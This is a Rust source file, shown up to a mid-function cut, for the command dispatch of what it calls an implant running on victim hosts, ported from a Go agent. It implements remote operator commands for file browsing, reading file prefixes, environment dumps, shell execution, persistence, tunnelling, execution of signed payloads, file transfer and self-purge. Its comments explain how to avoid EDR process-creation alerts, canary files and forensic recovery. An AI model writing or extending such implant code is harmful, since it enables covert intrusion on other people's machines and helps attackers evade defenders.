//! The thin-tier commands: the ones whose Go counterparts wrap the standard
//! library and nothing else.
//!
//! # What a reply is, and why it is a string
//!
//! The Go handlers return `(string, error)` and the operator reads that string
//! in their console. So the string IS the interface — its wording, its column
//! layout, its field order and its punctuation are all contract, and
//! `testdata/thin-vectors.json` pins them whole rather than by prefix. A port
//! that produced the right data in a different shape would look like a working
//! command and read like a broken one.
//!
//! # A working directory per OPERATOR, not per process
//!
//! `cd` does not call [`std::env::set_current_dir`], and the omission is the
//! whole design. The Go side used to chdir, which moved the WHOLE IMPLANT: one
//! operator's `cd /tmp` sent a second operator's next relative path somewhere
//! nobody chose, and because commands arrive on a per-stream task they already
//! run concurrently. On a victim host that is how you touch a file you did not
//! mean to touch. The directory therefore lives per session key — the source
//! peer, which the protocol layer already knows — and [`resolve_path`] is the
//! one place that turns what an operator typed into an absolute path. See
//! `pkg/command/sessioncwd.go` for the original.
//!
//! A command that is given a relative path and does not call [`resolve_path`]
//! reads the PROCESS directory and quietly operates on the wrong file, so the
//! integration tests check each one that takes a path.
//!
//! # What is deliberately NOT here
//!
//! NOTHING IN TIER A IS ABSENT, and this paragraph said seven names were.
//!
//! It named seven of them, said [`carries`] reports false for each, and claimed
//! a test pinned that. The retired wording is quoted in the ledger rather than
//! here, because `no_module_doc_claims_a_carried_command_is_absent` reads this
//! file and cannot tell an explanation from a relapse.
//!
//! All seven are in [`CARRIED`] with a dispatch arm, [`carries`] returns TRUE
//! for every one, and there is no such test — `tests/thin_commands.rs` asserts
//! the OPPOSITE for all twenty Tier A names, and `tests/refusal.rs` would fail
//! if anybody acted on the old text. It was true when written and the dispatch
//! grew past it over roughly a hundred and forty commits without the doc
//! moving, which made it the authoritative in-tree description of the thing
//! this whole branch is about. Found by review 2026-11-30.
//!
//! WHAT THE SEVEN ACTUALLY DO, since the list itself was worth keeping: `ps`
//! and `run` shell out through `exec`, `scan` opens sockets, `kill` and `purge`
//! end the process, and `retime` and `reident` answer about a beacon this core
//! does not have — so they answer by refusing their own work rather than by
//! being missing. The Go side's equivalent sentence
//! (`pkg/command/thinvectors_test.go`, shipped in `thin-vectors.json`'s note)
//! is still true: it says those seven are not in THAT FILE and each needs its
//! own treatment, which is what happened.
//!
//! A half-ported handler that answers is still worse than one that says it is
//! absent, because an operator cannot tell the difference until the reply is
//! wrong. That is why each of the seven refuses by name.
//!
//! # Where this port does NOT match Go, by construction
//!
//! Error text for a failing filesystem call. Go renders `open /x/y: no such
//! file or directory`; Rust's [`std::io::Error`] renders `No such file or
//! directory (os error 2)`. Reproducing Go's wording would mean carrying an
//! errno-to-phrase table and the syscall name for every call site, so the
//! vectors pin the two USAGE errors — which this port does reproduce exactly —
//! and the difference in operating-system error text is accepted and recorded
//! rather than hidden.
//!
//! # Why `NotMine` is a third outcome
//!
//! A later task answers every registered command this core does not carry with
//! a refusal that names the missing capability and points the operator at
//! `--via`. That task consumes this dispatch, so "this core does not carry it"
//! has to be distinguishable from "it ran and failed". Collapsing the two would
//! give the operator the wrong next step: rebuild wider, when the answer is run
//! it from a peer that has it.
//!
//! AN UNREGISTERED NAME IS NOT RUN AS A SHELL COMMAND.
//! `pkg/command/executor.go` ends in `e.fallback.Execute(ctx, payload)`
//! with `NewShellCommand()` as the fallback, pinned by
//! `executor_test.go` (a pipeline returns "2"; `$HOME` expands), and
//! `controller/repl.go` sends the raw input line for anything the REPL
//! does not claim. So `cat /etc/hosts` works on a Go peer and does not
//! here. DELIBERATE: an implicit `/bin/sh` on every typo is a
//! process-creation event on an EDR-watched host. The refusal names
//! `run` so the way out is in the answer rather than in a reader's
//! memory. Added 2026-11-30, after a review found the divergence
//! recorded nowhere.

use std::collections::HashMap;
use std::fs::{self, File, Metadata};
use std::io::Read;
use std::path::{Component, Path, PathBuf};
use std::sync::{OnceLock, RwLock};

use base64::Engine as _;

use crate::beacon;
use crate::command_verify::OperatorKey;
use crate::corecfg::Config;
use crate::exec;
use crate::file;
use crate::gatekeeper;
use crate::morph;
use crate::scan;
use chrono::{DateTime, Local};
use serde::Serialize;
use sha1::Sha1;
use sha2::{Digest, Sha256};

/// What a dispatched command answered.
#[derive(Debug)]
pub enum Reply {
    /// The command ran. The string is what the operator sees.
    Ok(String),
    /// The command ran and refused. The string is the operator-facing wording;
    /// for the cases the vectors cover it is Go's, character for character.
    Err(String),
    /// This core does not carry the name at all. Not an error: see the module
    /// docs.
    NotMine,
    /// The command ran, and the process must end once the reply is on the wire.
    ///
    /// A SEPARATE VARIANT RATHER THAN A HANDLER THAT EXITS, because the reply
    /// has not been sent when the handler runs. A `kill` that ended the process
    /// itself would be correct about the effect and silent about it: the
    /// operator would see a timeout, which is exactly what a LOST implant looks
    /// like, and the two need telling apart. The caller sends the reply, waits
    /// [`crate::exec::SHUTDOWN_DELAY`], and then acts.
    OkThenShutdown(String, exec::Shutdown),
}

/// The session a caller with no mesh identity belongs to — a local IPC caller,
/// or a test. Go spells it the same way.
pub const LOCAL_SESSION: &str = "local";

/// The names this module answers.
///
/// `info` is here even though the tier table calls it Tier C, and the contract
/// names the exception itself: `refusal-vectors.json` says `info` is ungrouped
/// and has NO not-carried vector, "because the second core implements it, so it
/// is never refused". A peer that could not answer `info` would be a peer the
/// controller cannot identify at all.
const CARRIED: &[&str] = &[
    "cd",
    "download",
    "env",
    "gatekeeper",
    "hash",
    "info",
    "kill",
    "ls",
    "lsjson",
    "mkdir",
    "morph",
    "peek",
    "persist",
    "ps",
    "purge",
    "pwd",
    "reident",
    "retime",
    "run",
    "scan",
    "tunnel",
    "upload",
];

/// The names this core carries, for a caller that needs to cross-check them
/// against the tier table.
pub fn carried() -> &'static [&'static str] {
    CARRIED
}

/// Whether this core carries `name`.
///
/// The refusal task reads this to decide whether a name needs the
/// capability-unavailable answer or is simply unknown.
pub fn carries(name: &str) -> bool {
    CARRIED.contains(&name)
}

/// Run one thin-tier command on behalf of `session`.
///
/// `session` names whose working directory relative paths resolve against: the
/// source peer for a mesh-delivered command, [`LOCAL_SESSION`] otherwise.
/// `args` is the raw argument string, exactly as the Go side takes it — the
/// handlers split it themselves, and reproducing that keeps the error wording
/// for a missing or malformed argument identical.
///
/// `cfg` is the build's own identity, which `info` answers from. It is a
/// parameter of the dispatch rather than a global because there is exactly one
/// configuration per process and it is read at startup: a second source for
/// "which profile is this" is a second answer that can disagree with the
/// refusal text's.
pub fn dispatch(cfg: &Config, session: &str, name: &str, args: &str) -> Reply {
    let r = match name {
        "pwd" => Ok(session_cwd(session).to_string_lossy().into_owned()),
        "cd" => cd(session, args),
        "ls" => ls(session, args),
        "lsjson" => lsjson(session, args),
        "mkdir" => mkdir(session, args),
        "hash" => hash(session, args),
        "peek" => peek(session, args),
        "env" => Ok(env()),
        "info" => Ok(info(cfg, session)),
        "ps" => ps(),
        "run" => exec::run(args),
        // CARRIED, and they always refuse: this core has no HTTPS-polling
        // beacon in any profile, and the honest answer names the flag that
        // would give a rascal one. A capability refusal would send the operator
        // to rebuild a wider profile, which cannot help. See beacon.rs.
        "retime" => beacon::retime(args),
        "reident" => beacon::reident(args),
        "scan" => scan::scan(args),
        // OFF DARWIN THIS REPORTS NO RESULT, not a clean one — which matters
        // because this core's usual home is Linux, so the wrong answer would be
        // the common one. See gatekeeper.rs.
        "gatekeeper" => gatekeeper::gatekeeper(args),
        // `persist`: ALL TEN VERBS, and the three families the platform makes
        // real. An unknown verb answers with the usage line rather than an
        // error, which is the reference's choice: a typo should put the list in
        // front of the operator.
        "persist" => crate::persist::persist(args),
        // `tunnel`: THREE VERBS, and an unknown one is a NAMED REFUSAL rather
        // than a usage line — `unknown subcommand: <verb> (use: deploy,
        // revert, status)`, which is the reference's own answer and is pinned
        // as `unknown_subcommand` in the vectors. The paragraph above used to
        // sit over this arm as well (review D-M7), saying the opposite of what
        // this verb does.
        "tunnel" => crate::tunnel::verb(args),
        // THE TWO THAT OPEN A SECOND STREAM, and the session is what they dial:
        // for a mesh command it is the operator's peer id, and for a local
        // caller there is nobody to dial. Their headers are the OPPOSITE of
        // their names — see file.rs.
        "download" => file::download(session, args),
        "upload" => file::upload(session, args),
        // THE ONE THAT EXECUTES BYTES — and this comment sat above `scan` until
        // 2026-11-24, which is a scanner and verifies nothing. The key comes
        // from `cfg`, the same single source the refusal text and `info` read; a
        // second place to ask "who is the operator" is a second answer that can
        // disagree.
        //
        // A build with no usable key refuses with the SAME text as a bad
        // signature, which is what Go does: its signing.Verify has no keys to
        // try and returns false. An operator reading "signature verification
        // failed" on a keyless build is being told the truth.
        "morph" => match OperatorKey::from_config(cfg) {
            Ok(key) => morph::morph(&key, args),
            Err(_) => Err(format!(
                "morph rejected: {}",
                morph::MorphError::BadSignature
            )),
        },
        // ENDS THE PROCESS, so they return early: their reply does not go
        // through the Ok/Err mapping below.
        "kill" => {
            let (reply, what) = exec::kill();
            return Reply::OkThenShutdown(reply, what);
        }
        "purge" => {
            let (reply, what) = exec::purge();
            return Reply::OkThenShutdown(reply, what);
        }
        _ => return Reply::NotMine,
    };
    match r {
        Ok(s) => Reply::Ok(s),
        Err(e) => Reply::Err(e),
    }
}

// ---------------------------------------------------------------------------
// The session table
// ---------------------------------------------------------------------------

fn table() -> &'static RwLock<HashMap<String, PathBuf>> {
    static T: OnceLock<RwLock<HashMap<String, PathBuf>>> = OnceLock::new();
    T.get_or_init(|| RwLock::new(HashMap::new()))
}

/// The directory this session's relative paths resolve against.
///
/// Falls back to the process directory, which is the right answer for a session
/// that has never run `cd`.
pub fn session_cwd(session: &str) -> PathBuf {
    if let Ok(t) = table().read() {
        if let Some(d) = t.get(session) {
            return d.clone();
        }
    }
    std::env::current_dir().unwrap_or_else(|_| PathBuf::from("."))
}

/// Record this session's directory. The path is expected to be absolute and to
/// exist; `cd` checks both before calling.
pub fn set_session_cwd(session: &str, dir: PathBuf) {
    if let Ok(mut t) = table().write() {
        t.insert(session.to_string(), dir);
    }
}

/// Drop a session's directory.
///
/// Go has no equivalent and its table therefore grows one entry per source peer
/// for the life of the process, never pruned. The leak is small — a peer id and
/// a path — but it is unbounded in the number of operators and peers that have
/// ever tasked the host, so this side offers the other half of the pair. The
/// tests also use it to keep one case's `cd` out of another's `pwd`.
pub fn forget_session(session: &str) {
    if let Ok(mut t) = table().write() {
        t.remove(session);
    }
}

/// Turn whatever an operator typed into an absolute path, against THEIR
/// directory.
///
/// This is the one place that does it, mirroring Go's `ResolvePath`. The
/// cleaning is LEXICAL — `.` and `..` are resolved by text, and no symlink is
/// followed. That matters beyond fidelity: on macOS the system scratch
/// directory lives under `/var`, a symlink to `/private/var`, so canonicalising
/// would answer a path the operator never typed, in every reply and every
/// follow-up command.
pub fn resolve_path(session: &str, p: &str) -> PathBuf {
    let p = p.trim();
    if p.is_empty() {
        return session_cwd(session);
    }
    // `~` is the operator's shorthand, not the shell's here: nothing expands it
    // for us, and a literal "~/x" would create a directory called "~".
    let expanded: PathBuf = if p == "~" || p.starts_with("~/") {
        match home_dir() {
            Some(h) => h.join(p.trim_start_matches('~').trim_start_matches('/')),
            None => PathBuf::from(p),
        }
    } else {
        PathBuf::from(p)
    };
    if expanded.is_absolute() {
        return clean(&expanded);
    }
    clean(&session_cwd(session).join(expanded))
}

/// `filepath.Clean`, lexically: drop `.`, fold `..` into the preceding element,
/// collapse repeated separators.
///
/// `..` at the root is dropped, because the root has no parent; a leading `..`
/// in a RELATIVE path is kept, because dropping it would silently change which
/// directory the path names.
fn clean(p: &Path) -> PathBuf {
    let mut out: Vec<Component> = Vec::new();
    for c in p.components() {
        match c {
            Component::CurDir => {}
            Component::ParentDir => match out.last() {
                Some(Component::Normal(_)) => {
                    out.pop();
                }
                Some(Component::RootDir) | Some(Component::Prefix(_)) => {}
                _ => out.push(c),
            },
            other => out.push(other),
        }
    }
    if out.is_empty() {
        return PathBuf::from(".");
    }
    out.iter().collect()
}

fn home_dir() -> Option<PathBuf> {
    // `os.UserHomeDir()`'s rule, which is the one an operator's `~` means.
    let key = if cfg!(windows) { "USERPROFILE" } else { "HOME" };
    std::env::var_os(key)
        .map(PathBuf::from)
        .filter(|p| !p.as_os_str().is_empty())
}

// ---------------------------------------------------------------------------
// The commands
// ---------------------------------------------------------------------------

fn cd(session: &str, args: &str) -> Result<String, String> {
    let raw = args.trim();
    let target = if raw.is_empty() {
        // `cd` with no argument means home, as it does in a shell.
        home_dir().ok_or_else(|| "cannot determine the home directory".to_string())?
    } else {
        resolve_path(session, raw)
    };

    let md = fs::metadata(&target).map_err(|e| e.to_string())?;
    if !md.is_dir() {
        return Err(format!("not a directory: {}", target.to_string_lossy()));
    }
    // NOT set_current_dir. See the module docs: that moved the whole implant.
    set_session_cwd(session, target.clone());
    Ok(format!(
        "Changed directory to: {}",
        target.to_string_lossy()
    ))
}

/// The three-column listing.
///
/// The column widths are not fixed: Go pipes this through `text/tabwriter` with
/// a padding of two, so each column is as wide as its widest cell plus two, and
/// the last cell on a line is not padded at all. Hard-coding the widths that
/// happen to come out of a short listing would drift the moment a name or a
/// size got longer, which is precisely the kind of difference an operator
/// reading two rascals side by side would notice and could not explain.
fn ls(session: &str, args: &str) -> Result<String, String> {
    let dir = resolve_path(session, args);
    let mut entries: Vec<_> = fs::read_dir(&dir)
        .map_err(|e| e.to_string())?
        .filter_map(|e| e.ok())
        .collect();
    // `os.ReadDir` returns entries sorted by filename; the listing's order is
    // part of what an operator compares between two hosts.
    entries.sort_by_key(|e| e.file_name());

    let mut rows: Vec<[String; 3]> = vec![["MODE".into(), "SIZE".into(), "NAME".into()]];
    for e in entries {
        let is_dir = e.file_type().map(|t| t.is_dir()).unwrap_or(false);
        let (mode, size) = match e.metadata() {
            // A directory's size is shown as "-": its on-disk size is the size
            // of its entry table, which tells an operator nothing.
            Ok(md) => (
                mode_string(&md),
                if md.is_dir() {
                    "-".to_string()
                } else {
                    md.len().to_string()
                },
            ),
            // Go falls back to the TYPE when it cannot stat the entry, and still
            // lists it. A name an operator cannot see is worse than a row with
            // one unknown column.
            Err(_) => (type_only_mode(is_dir), "-".to_string()),
        };
        let mut name = e.file_name().to_string_lossy().into_owned();
        if is_dir {
            name.push('/');
        }
        rows.push([mode, size, name]);
    }
    Ok(tabulate(&rows, 2))
}

/// `text/tabwriter`'s layout for a table whose every line has the same number
/// of cells: each column is `max(cell width) + padding` wide, and the trailing
/// cell of a line is written as is.
///
/// Widths are counted in CHARACTERS rather than bytes, as tabwriter counts
/// runes — a non-ASCII filename would otherwise push its row out of line.
fn tabulate(rows: &[[String; 3]], padding: usize) -> String {
    let n = rows.first().map(|r| r.len()).unwrap_or(0);
    let mut widths = vec![0usize; n];
    for r in rows {
        // The last cell is trailing: tabwriter neither pads it nor counts it.
        for (i, cell) in r.iter().enumerate().take(n - 1) {
            widths[i] = widths[i].max(cell.chars().count() + padding);
        }
    }
    let mut out = String::new();
    for r in rows {
        for (i, cell) in r.iter().enumerate() {
            if i == n - 1 {
                out.push_str(cell);
            } else {
                out.push_str(cell);
                for _ in 0..widths[i] - cell.chars().count() {
                    out.push(' ');
                }
            }
        }
        out.push('\n');
    }
    out
}

/// The mode column, exactly as Go's `os.FileMode.String()` renders it.
///
/// # It is NOT nine permission characters behind `d` or `-`
///
/// `FileMode.String()` writes EVERY type bit the mode carries, in the order of
/// `io/fs`'s own `"dalTLDpSugct?"` table, and only falls back to a single `-`
/// when there is none — then the nine permission characters. So the column is
/// not always ten wide: a sticky directory is `dtrwxrwxrwx`, a character device
/// `Dcrw-rw-rw-`, a setuid binary `urwxr-xr-x`.
///
/// THIS WAS WRONG AND IT WAS OPERATOR-VISIBLE. The port rendered `d` or `-` and
/// nothing else. MEASURED LIVE on mesh A 2026-12-08, `fld-a-rust` against
/// `fld-a-r1` in one controller session:
///
/// ```text
///     ls /etc   /etc/mtab   go Lrwxrwxrwx     this core -rwxrwxrwx
///     ls /      /tmp        go dtrwxrwxrwx    this core drwxrwxrwx
/// ```
///
/// An operator comparing two hosts could not tell a symlink from a regular
/// file, and `/tmp` world-writable WITHOUT the sticky bit is a finding they
/// would act on where the real thing is ordinary. `lsjson`'s `permissions`
/// field is the same value, so both commands carried it.
///
/// It was invisible because `thin-vectors.json`'s fixture was one regular file
/// and one directory, so `d` and `-` were the only letters any row needed. The
/// Go emitter grew a symlink, a sticky directory, a setuid file, a setgid file
/// and a fifo first; the replay then failed on its own.
///
/// # The bit mapping is Go's, not the kernel's
///
/// Go builds its own `FileMode` from `st_mode` in `os/stat_unix.go`:
/// `S_IFBLK` -> Device, `S_IFCHR` -> Device|CharDevice (so `Dc`, two letters),
/// `S_IFDIR` -> Dir, `S_IFIFO` -> NamedPipe, `S_IFLNK` -> Symlink,
/// `S_IFREG` -> nothing, `S_IFSOCK` -> Socket; plus Setgid, Setuid and Sticky
/// from `S_ISGID`, `S_ISUID` and `S_ISVTX`. `ModeAppend`, `ModeExclusive`,
/// `ModeTemporary` and `ModeIrregular` have no unix source and are therefore
/// unreachable here, which is why `a`, `l`, `T` and `?` cannot appear.
///
/// NOT PORTABLE, and the vectors file says so: this is the unix rendering, and
/// on a platform without unix permission bits the column cannot agree with
/// Go's by construction.
#[cfg(unix)]
fn mode_string(md: &Metadata) -> String {
    use std::os::unix::fs::PermissionsExt;
    mode_string_from_bits(md.permissions().mode())
}

/// The rendering itself, over raw `st_mode` bits.
///
/// SPLIT OUT SO IT CAN BE SWEPT. A `Metadata` cannot be synthesised, so a test
/// over `mode_string` can only reach the handful of shapes a scratch directory
/// can hold — which is exactly how the missing type letters survived. This
/// signature takes the number, so `the_mode_column_matches_gos_filemode_string`
/// can replay every type-and-bit combination the Go side emits.
#[cfg(unix)]
fn mode_string_from_bits(bits: u32) -> String {
    let mut s = String::with_capacity(12);

    // The type letters, in io/fs's order. `S_IFMT` is the type field; the
    // suid/sgid/sticky bits are separate and come after the type letter,
    // because `u`, `g` and `t` sit later in "dalTLDpSugct?" than `d` and `L`.
    const S_IFMT: u32 = 0o170000;
    match bits & S_IFMT {
        0o040000 => s.push('d'), // S_IFDIR
        0o120000 => s.push('L'), // S_IFLNK
        0o060000 => s.push('D'), // S_IFBLK -> Device
        0o020000 => {
            // S_IFCHR -> Device|CharDevice, and BOTH letters are written:
            // `D` comes before `c` in the table.
            s.push('D');
        }
        0o010000 => s.push('p'), // S_IFIFO
        0o140000 => s.push('S'), // S_IFSOCK
        _ => {}                  // S_IFREG, and anything else, contribute nothing
    }
    if bits & 0o4000 != 0 {
        s.push('u'); // S_ISUID
    }
    if bits & 0o2000 != 0 {
        s.push('g'); // S_ISGID
    }
    if bits & S_IFMT == 0o020000 {
        s.push('c'); // the CharDevice half of S_IFCHR, after u and g
    }
    if bits & 0o1000 != 0 {
        s.push('t'); // S_ISVTX
    }
    // GO'S OWN FALLBACK: with no type bit at all the column opens with a
    // single `-`. A regular file with no suid/sgid/sticky bit is the only way
    // to get here, and it is the common case.
    if s.is_empty() {
        s.push('-');
    }

    for shift in [6, 3, 0] {
        let g = (bits >> shift) & 0o7;
        s.push(if g & 0o4 != 0 { 'r' } else { '-' });
        s.push(if g & 0o2 != 0 { 'w' } else { '-' });
        s.push(if g & 0o1 != 0 { 'x' } else { '-' });
    }
    s
}

#[cfg(not(unix))]
fn mode_string(md: &Metadata) -> String {
    // Stated rather than faked. Go's FileMode.String() on Windows renders the
    // type bits and `-rw-rw-rw-` or `-r--r--r--` from the read-only flag, which
    // is the one permission the platform actually reports.
    let ro = md.permissions().readonly();
    let perms = if ro { "r--r--r--" } else { "rw-rw-rw-" };
    format!("{}{}", if md.is_dir() { 'd' } else { '-' }, perms)
}

fn type_only_mode(is_dir: bool) -> String {
    if is_dir {
        "d---------".into()
    } else {
        "----------".into()
    }
}

#[derive(Serialize)]
struct LsJsonEntry {
    name: String,
    size: u64,
    modified: String,
    #[serde(rename = "isDir")]
    is_dir: bool,
    permissions: String,
}

#[derive(Serialize)]
struct LsJsonOut {
    path: String,
    entries: Vec<LsJsonEntry>,
}

fn lsjson(session: &str, args: &str) -> Result<String, String> {
    let dir = resolve_path(session, args);
    let mut raw: Vec<_> = fs::read_dir(&dir)
        .map_err(|e| e.to_string())?
        .filter_map(|e| e.ok())
        .collect();
    raw.sort_by_key(|e| e.file_name());

    let mut entries = Vec::with_capacity(raw.len());
    for e in raw {
        let is_dir = e.file_type().map(|t| t.is_dir()).unwrap_or(false);
        let mut entry = LsJsonEntry {
            name: e.file_name().to_string_lossy().into_owned(),
            size: 0,
            modified: String::new(),
            is_dir,
            permissions: String::new(),
        };
        // Go fills the metadata fields only when it can stat, and emits the
        // entry either way — so an unreadable entry appears with zeroes rather
        // than disappearing from the listing.
        if let Ok(md) = e.metadata() {
            // A directory reports ZERO, which the vectors pin and which caught
            // this port: `md.len()` gives 64 on APFS where Go gives 0.
            entry.size = if md.is_dir() { 0 } else { md.len() };
            entry.modified = modified_minute(&md);
            entry.permissions = mode_string(&md);
            entry.is_dir = md.is_dir();
        }
        entries.push(entry);
    }
    let out = LsJsonOut {
        path: dir.to_string_lossy().into_owned(),
        entries,
    };
    serde_json::to_string(&out).map_err(|e| format!("marshal: {e}"))
}

/// The `YYYY-MM-DD HH:MM` stamp `lsjson` carries, in the host's LOCAL zone.
///
/// The vectors substitute the value out, because it is a wall-clock minute, so
/// no test can see the zone. It is local anyway, because Go's
/// `info.ModTime().Format(...)` is, and an operator comparing a Rust rascal's
/// listing against a Go rascal's on the same host would otherwise read times
/// that differ by the host's offset and mean the same instant.
fn modified_minute(md: &Metadata) -> String {
    match md.modified() {
        Ok(t) => DateTime::<Local>::from(t)
            .format("%Y-%m-%d %H:%M")
            .to_string(),
        // Go leaves the field empty when it cannot stat; a platform that cannot
        // report a modification time gets the same treatment rather than a
        // fabricated epoch, which would read as a real date.
        Err(_) => String::new(),
    }
}

fn mkdir(session: &str, args: &str) -> Result<String, String> {
    // The usage check reads the RAW argument: resolve_path turns "" into the
    // session directory, which would silently mean "mkdir ." instead of a usage
    // error.
    if args.trim().is_empty() {
        return Err("usage: mkdir <path>".into());
    }
    let path = resolve_path(session, args);
    fs::create_dir_all(&path).map_err(|e| format!("mkdir: {e}"))?;
    Ok(format!("Created directory: {}", path.to_string_lossy()))
}

/// MD5 / SHA-1 / SHA-256 of the running image (no argument) or of a file.
///
/// All three, because the mesh already carries the SHA-256 and VirusTotal is
/// looked up by it, but AV and EDR feeds and YARA rules are frequently keyed on
/// the SHA-1 or the legacy MD5 — so an operator asking "is this build already
/// indexed" needs the forms a defender would have.
fn hash(session: &str, args: &str) -> Result<String, String> {
    // "self" is derived from the RAW argument. resolve_path turns "" into the
    // session directory, so asking it first would hash the directory instead of
    // the running binary.
    let is_self = args.trim().is_empty();
    let path = if is_self {
        self_exe_path().map_err(|e| format!("resolve running binary: {e}"))?
    } else {
        resolve_path(session, args)
    };

    let (md5, sha1, sha256, size) = hash_file_all(&path)?;
    let target = if is_self {
        format!("running implant ({})", path.to_string_lossy())
    } else {
        path.to_string_lossy().into_owned()
    };
    Ok(format!(
        "Target: {target}\nSize:   {size} bytes\nMD5:    {md5}\nSHA1:   {sha1}\nSHA256: {sha256}"
    ))
}

/// Stream `path` ONCE through all three digests.
///
/// Streaming rather than reading the file in keeps memory flat on a large
/// implant and works on `/proc/self/exe`, whose size the kernel does not report
/// ahead of the read — a size-first implementation would hash zero bytes there
/// and return the digests of nothing, which look exactly like digests.
fn hash_file_all(path: &Path) -> Result<(String, String, String, u64), String> {
    let mut f = File::open(path).map_err(|e| e.to_string())?;
    let mut md5 = md5::Context::new();
    let mut s1 = Sha1::new();
    let mut s256 = Sha256::new();
    let mut buf = vec![0u8; 64 * 1024];
    let mut total: u64 = 0;
    loop {
        let n = f.read(&mut buf).map_err(|e| e.to_string())?;
        if n == 0 {
            break;
        }
        md5.consume(&buf[..n]);
        s1.update(&buf[..n]);
        s256.update(&buf[..n]);
        total += n as u64;
    }
    Ok((
        format!("{:x}", md5.compute()),
        format!("{:x}", s1.finalize()),
        format!("{:x}", s256.finalize()),
        total,
    ))
}

/// The path of THIS running binary.
///
/// On Linux `/proc/self/exe` is preferred, because the kernel still serves it
/// after the binary has been unlinked from disk — memfd and anti-forensic
/// staging — where `current_exe()` yields a "(deleted)" path that will not
/// open.
pub(crate) fn self_exe_path() -> Result<PathBuf, String> {
    #[cfg(target_os = "linux")]
    {
        let proc = Path::new("/proc/self/exe");
        if fs::metadata(proc).is_ok() {
            return Ok(proc.to_path_buf());
        }
    }
    std::env::current_exe().map_err(|e| e.to_string())
}

/// How much of a file `peek` will ever return, whatever was asked for.
///
/// The bound is the command's purpose twice over: it keeps a large file off the
/// mesh when the caller only wants a header, and on a suspected canary or
/// honeyfile it keeps the read that would trip the tripwire as small as
/// possible.
const PEEK_MAX_BYTES: usize = 64 * 1024;

#[derive(Serialize)]
struct PeekOut {
    path: String,
    /// The whole file's size on disk, not the prefix's.
    size: u64,
    /// Bytes actually returned.
    read: usize,
    /// True when the prefix covers the whole file.
    eof: bool,
    b64: String,
}

fn peek(session: &str, args: &str) -> Result<String, String> {
    // Args: <path> <maxbytes>. The count is the LAST whitespace-separated token
    // so that the path may itself contain spaces — splitting on the first space
    // would make every path with a space in it unreachable.
    let raw = args.trim();
    let idx = match raw.rfind(' ') {
        Some(i) => i,
        None => return Err("usage: peek <path> <maxbytes>".into()),
    };
    let path = resolve_path(session, &raw[..idx]);
    let n: usize = match raw[idx + 1..].trim().parse::<i64>() {
        // A zero or negative count is a typo, not a request for no bytes;
        // answering it with an empty success would hide the mistake.
        Ok(v) if v > 0 => v.min(PEEK_MAX_BYTES as i64) as usize,
        _ => return Err("invalid maxbytes".into()),
    };

    let md = fs::metadata(&path).map_err(|e| e.to_string())?;
    if md.is_dir() {
        return Err(format!("{} is a directory", path.to_string_lossy()));
    }

    let mut f = File::open(&path).map_err(|e| e.to_string())?;
    let mut buf = vec![0u8; n];
    // Fill the buffer or hit the end: one short read is not the end of a file,
    // and treating it as one would silently truncate the prefix.
    let mut read = 0usize;
    while read < n {
        match f.read(&mut buf[read..]) {
            Ok(0) => break,
            Ok(k) => read += k,
            Err(e) => return Err(e.to_string()),
        }
    }
    buf.truncate(read);

    let out = PeekOut {
        path: path.to_string_lossy().into_owned(),
        size: md.len(),
        read,
        eof: read as u64 >= md.len(),
        b64: base64::engine::general_purpose::STANDARD.encode(&buf),
    };
    serde_json::to_string(&out).map_err(|e| format!("marshal: {e}"))
}

/// Variable-name fragments whose VALUE never reaches the operator.
///
/// The matching is on the NAME, never on the value: guessing from the value
/// would both miss a secret with an innocent shape and redact a path that
/// happened to look like one.
///
/// The first eight are Go's list. `PASSWD` is this side's addition, and it is a
/// gap in Go's: `PASSWORD` does not match `LDAP_PASSWD`, so Go reports that
/// value in clear, over the mesh and into a transcript. Redacting more is the
/// safe direction for a divergence in this particular command.
const SECRET_FRAGMENTS: &[&str] = &[
    "PSK",
    "SECRET",
    "TOKEN",
    "KEY",
    "PASSWORD",
    "CREDENTIAL",
    "AWS_SECRET",
    "PRIVATE",
    "PASSWD",
];

fn env() -> String {
    // Sorted as KEY=VALUE strings BEFORE redaction, which is Go's order. Sorting
    // afterwards would move a redacted line relative to its neighbours, because
    // "<REDACTED>" does not sort where the value did.
    let mut vars: Vec<String> = std::env::vars_os()
        .map(|(k, v)| format!("{}={}", k.to_string_lossy(), v.to_string_lossy()))
        .collect();
    vars.sort();

    vars.into_iter()
        .map(|v| {
            let key = match v.find('=') {
                Some(i) => &v[..i],
                None => v.as_str(),
            };
            let upper = key.to_uppercase();
            if SECRET_FRAGMENTS.iter().any(|f| upper.contains(f)) {
                format!("{key}=<REDACTED>")
            } else {
                v.clone()
            }
        })
        .collect::<Vec<_>>()
        .join("\n")
}

/// What a peer answers when the controller asks who it is.
///
/// # The lines are a contract, not a report
///
/// `controller/colorize.go` names five keys as load-bearing — `Elevated`,
/// `BOFLoader`, `Profile`, `Caps`, `SelfSHA256` — and
/// `controller/bluecheck.go` cuts the prefix `SelfSHA256:` out of this text by
/// hand to map a running implant to a tracked hash. A peer that reported the
/// same facts under different keys would look like one with no capabilities, no
/// hash and no privileges, and the operator would be greyed out of commands it
/// can actually run.
///
/// # A fact this core cannot establish is ABSENT
///
/// The rule `pkg/command/info.go` states for its Domain line, followed here for
/// every such fact: no line at all, and absence means "could not tell" — never
/// a default and never a guess. `Domain` (the passively-read AD domain) and the
/// two link lines are therefore missing from this core's answer rather than
/// filled with a placeholder, which a consumer would read as a fact.
fn info(cfg: &Config, session: &str) -> String {
    // THE COLUMN LAYOUT IS GO'S, and it is contract for the same reason `ls`'s
    // is: an operator reads two peers' answers one under the other. Go pads
    // most keys so the value starts at column 11, and the three Self* keys so
    // it starts at column 12 — that second column is wider because
    // "SelfSHA256:" is itself 11 characters. A test pins both widths.
    let mut out = String::new();
    out.push_str(&format!("OS/Arch:   {}/{}\n", go_os(), go_arch()));
    out.push_str(&format!("Hostname:  {}\n", hostname()));
    out.push_str(&format!("Username:  {}\n", username()));
    // Elevated is a REAL privilege check where this core can make one, and the
    // line is absent where it cannot: the web UI paints a red node and a
    // lightning badge off it, and a heuristic would paint that on a host where
    // it is not true.
    // MEASURED LIMIT: replacing this call with
    // `format!("Elevated:  {}", elevated().unwrap_or(false))` leaves the suite
    // green on a unix host, because `elevated()` never answers None here. The
    // unit test on elevated_line pins the RULE; this call site is what applies
    // it, and only the attended Windows run (parent plan Task 15) can observe
    // the difference end to end. It is on that task's list.
    out.push_str(&elevated_line(elevated()));
    out.push_str(&format!("PID:       {}\n", std::process::id()));
    // The SESSION's directory, for the same reason pwd reports it: after a `cd`
    // the process directory is not where this operator is.
    out.push_str(&format!(
        "CWD:       {}\n",
        session_cwd(session).to_string_lossy()
    ));
    // No in-memory BOF loader in this core. The web UI keys loader-only actions
